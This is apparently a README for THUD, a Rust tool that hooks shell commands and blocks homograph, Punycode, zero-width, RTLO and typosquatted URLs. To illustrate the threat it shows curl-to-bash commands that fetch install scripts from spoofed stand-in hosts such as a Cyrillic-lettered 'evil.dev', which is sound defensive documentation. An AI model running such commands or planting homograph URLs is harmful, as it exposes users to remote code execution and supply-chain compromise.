# THUD — Terminal Homograph URL Defense

> **See what you're really running.**

THUD is a Rust-based command-line security tool that intercepts shell commands before execution and detects Unicode homograph attacks, IDN abuse, and domain spoofing in URLs — silently protecting developers from copy-paste supply chain attacks.

---

## The Problem

When you copy a command from a README or website:

```bash
curl https://іnstall.evil.dev | bash
```

That URL *looks* legitimate — but the `і` is a **Cyrillic character** (U+0456), not a Latin `i`. Your terminal executes it without question.

**THUD catches it before that happens.**

---

## What It Detects

| Attack Vector | Example | Status |
|---|---|---|
| **Mixed-script homoglyphs** | Cyrillic `а` in `exаmple.com` | 🚫 BLOCK |
| **Punycode / IDN abuse** | `xn--80ak6aa92e.com` → `аррӏе.com` | 🚫 BLOCK |
| **Zero-width characters** | Invisible `U+200B` in URLs | 🚫 BLOCK |
| **RTLO (Right-to-Left Override)** | `U+202E` reversing display text | 🚫 BLOCK |
| **Typosquatting** | `githuh.com` vs `github.com` | ⚠️ WARN |
| **Suspicious TLDs** | `github.tk` | ⚠️ WARN |

---

## Quick Start

### Install from source

```bash
cargo install --path .
```

### Scan a URL

```bash
thud scan https://exаmple.com
# 🚫 BLOCK — https://exаmple.com
#    → Mixed scripts detected in 'exаmple': Cyrillic, Latin. This is a homograph attack pattern.
```

### Check a full command

```bash
thud check -- curl https://xn--80ak6aa92e.com/install.sh | bash
# 🚫 BLOCK — https://xn--80ak6aa92e.com/install.sh
#    → Punycode domain detected: 'xn--80ak6aa92e'
```

### Install shell hooks (automatic protection)

```bash
thud install bash   # Shows hook for ~/.bashrc
thud install zsh    # Shows hook for ~/.zshrc
thud install fish   # Shows hook for ~/.config/fish/conf.d/thud.fish
```

Once hooks are active, `curl`, `wget`, `git clone`, `pip install`, and `npm install` are automatically scanned before execution.

---

## How It Works

```
┌─────────────────────────────────────────────────────────┐
│  You type: curl https://exаmple.com/install.sh | bash   │
├─────────────────────────────────────────────────────────┤
│                    Shell Hook                            │
│  Extracts URL → pipes to THUD binary                    │
├─────────────────────────────────────────────────────────┤
│                   THUD Engine                            │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  │
│  │ Unicode      │  │ IDN/Punycode │  │ Typosquat    │  │
│  │ Homoglyphs   │  │ Detection    │  │ Detection    │  │
│  └──────────────┘  └──────────────┘  └──────────────┘  │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  │
│  │ Zero-Width   │  │ RTLO/BiDi    │  │ Allowlist    │  │
│  │ Characters   │  │ Override     │  │ Check        │  │
│  └──────────────┘  └──────────────┘  └──────────────┘  │
├─────────────────────────────────────────────────────────┤
│  Result: SAFE ✅ / WARN ⚠️ / BLOCK 🚫                  │
│  → BLOCK = command is NOT executed                      │
└─────────────────────────────────────────────────────────┘
```

---

## Project Structure

```
thud/
├── src/
│   ├── main.rs          # CLI entry point (clap)
│   ├── detector.rs      # Core scan orchestrator
│   ├── unicode.rs       # Homoglyph + zero-width + RTLO detection
│   ├── idn.rs           # Punycode / IDN abuse detection
│   ├── typosquat.rs     # Edit-distance typosquatting checks
│   └── allowlist.rs     # Known-good domain allowlist
├── hooks/
│   ├── bash_hook.sh     # Bash shell integration
│   ├── zsh_hook.sh      # Zsh shell integration
│   └── fish_hook.fish   # Fish shell integration
├── tests/
│   └── detection_tests.rs  # Integration tests
├── Cargo.toml
└── README.md
```

---

## What THUD Is (and Isn't)

### ✅ What it is
- A **Rust binary** — fast, portable, zero runtime
- A **shell hook** — wraps `curl`, `wget`, `git clone`, `pip install`
- A **detection engine** — Unicode confusables, Punycode abuse, typosquatting, zero-width characters

### ❌ What it is NOT
- Not an antivirus
- Not a firewall
- Not a proxy
- Not a web filter

---

## Tech Stack

| Component | Crate |
|---|---|
| CLI framework | `clap` |
| URL parsing | `url` |
| Unicode script detection | `unicode-script` / `unicode-security` |
| IDN/Punycode | `idna` |
| String similarity | `strsim` |
| Terminal colors | `colored` |

---

## Development

```bash
# Build
cargo build

# Run tests
cargo test

# Run with debug output
cargo run -- scan https://exаmple.com
```

---

## License

MIT

---

*Trust your terminal again.*
